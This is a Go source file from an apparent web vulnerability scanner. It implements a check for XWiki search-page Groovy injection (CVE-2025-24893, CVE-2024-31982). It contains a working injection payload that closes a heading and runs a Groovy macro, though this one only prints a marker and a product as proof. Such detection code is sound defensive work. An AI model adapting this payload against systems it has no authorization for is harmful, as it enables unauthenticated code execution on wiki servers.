package apps

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"net/http"
	"net/url"
	"regexp"
	"strconv"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(XWikiGroovy{}) }

const (
	ruleXWikiSolr     = "app.xwiki.cve-2025-24893"
	ruleXWikiDatabase = "app.xwiki.cve-2024-31982"
)

// xwikiRest finds an XWiki page's REST URL, whose prefix is the wiki's base.
var xwikiRest = regexp.MustCompile(`data-xwiki-rest-url="(/[^"]*?/)rest/`)

// XWikiGroovy checks XWiki's search pages, which render the search text in
// a heading as wiki syntax: closing it with }}} lets the text run its own
// macros, Groovy among them, for anyone, without credentials (code on the
// server, as the wiki):
//
//   - CVE-2025-24893 (before 15.10.11, 16.4.1 and 16.5.0): Main.SolrSearch
//     with media=rss, the default search. Exploited (CISA KEV).
//   - CVE-2024-31982 (before 14.10.20, 15.5.4 and 15.10-rc-1):
//     Main.DatabaseSearch.
//
// On XWiki (its pages' data-xwiki-rest-url, on the collected pages, the
// target's redirect, or /xwiki/bin/view/Main/), it asks each, through
// bin/get, with text closing the heading and printing a random marker
// followed by a product two random numbers make: that printed is the
// finding. Nothing else runs. Validated on 15.5.3, 15.10.10 and 15.10.11
// in test/labs/xwiki.
type XWikiGroovy struct{}

func (XWikiGroovy) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.xwiki-groovy",
		Name: "XWiki search Groovy injection (CVE-2025-24893, CVE-2024-31982)",
		Description: "On XWiki, asks SolrSearch (RSS) and DatabaseSearch with text that closes the heading and has Groovy " +
			"print a marker and a product: printed means anyone runs code on the wiki's server.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "xwiki", "java", "rce"},
		Rules:         []string{ruleXWikiSolr, ruleXWikiDatabase},
	}
}

// xwikiBase looks for XWiki where the collected pages didn't show it: the
// target's redirect (XWiki's root redirects to its home page), then the
// usual home page.
func xwikiBase(ctx context.Context, env *engine.Env) string {
	var tries []string
	if ex, err := env.HTTP.Get(ctx, env.Target.String()); err == nil {
		if loc, err := ex.Response.Location(); err == nil {
			tries = append(tries, loc.String())
		}
	}
	tries = append(tries, env.Target.ResolveReference(&url.URL{Path: "/xwiki/bin/view/Main/"}).String())
	for _, u := range tries {
		if pu, err := url.Parse(u); err != nil || !sameOrigin(pu, env.Target) {
			continue
		}
		if ex, err := env.HTTP.Get(ctx, u); err == nil {
			if m := xwikiRest.FindSubmatch(ex.Body); m != nil {
				return string(m[1])
			}
		}
	}
	return ""
}

func (XWikiGroovy) Run(ctx context.Context, env *engine.Env) error {
	base := ""
	for _, ex := range pages(env) {
		if m := xwikiRest.FindSubmatch(ex.Body); m != nil {
			base = string(m[1])
			break
		}
	}
	if base == "" {
		base = xwikiBase(ctx, env)
	}
	if base == "" {
		return nil
	}
	for _, p := range []struct{ rule, page, query string }{
		{ruleXWikiSolr, "Main/SolrSearch", "media=rss"},
		{ruleXWikiDatabase, "Main/DatabaseSearch", "outputSyntax=plain"},
	} {
		if err := ctx.Err(); err != nil {
			return err
		}
		m := make([]byte, 4)
		_, _ = rand.Read(m)
		head, tail := "yawast"+hex.EncodeToString(m[:2]), hex.EncodeToString(m[2:])
		a, b := airflowFactor(), airflowFactor()
		text := fmt.Sprintf(`}}}{{async async=false}}{{groovy}}println("%s" + "%s" + (%d*%d)){{/groovy}}{{/async}}`, head, tail, a, b)
		u := env.Target.ResolveReference(&url.URL{Path: base + "bin/get/" + p.page,
			RawQuery: p.query + "&text=" + url.QueryEscape(text)}).String()
		ex, err := env.HTTP.Get(ctx, u)
		want := head + tail + strconv.FormatInt(a*b, 10)
		if err != nil || !bytes.Contains(ex.Body, []byte(want)) {
			continue
		}
		ev := ex.Evidence()
		ev.Payload = text
		ev.Highlight = want
		ev.Data = map[string]string{"shown": "the search text closed its heading and Groovy printed the marker and " +
			"product: anyone runs code as the wiki"}
		env.Emit(finding.Finding{RuleID: p.rule, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: u, Method: http.MethodGet, Parameter: "text", ParameterIn: "query"}, Evidence: ev})
	}
	return nil
}
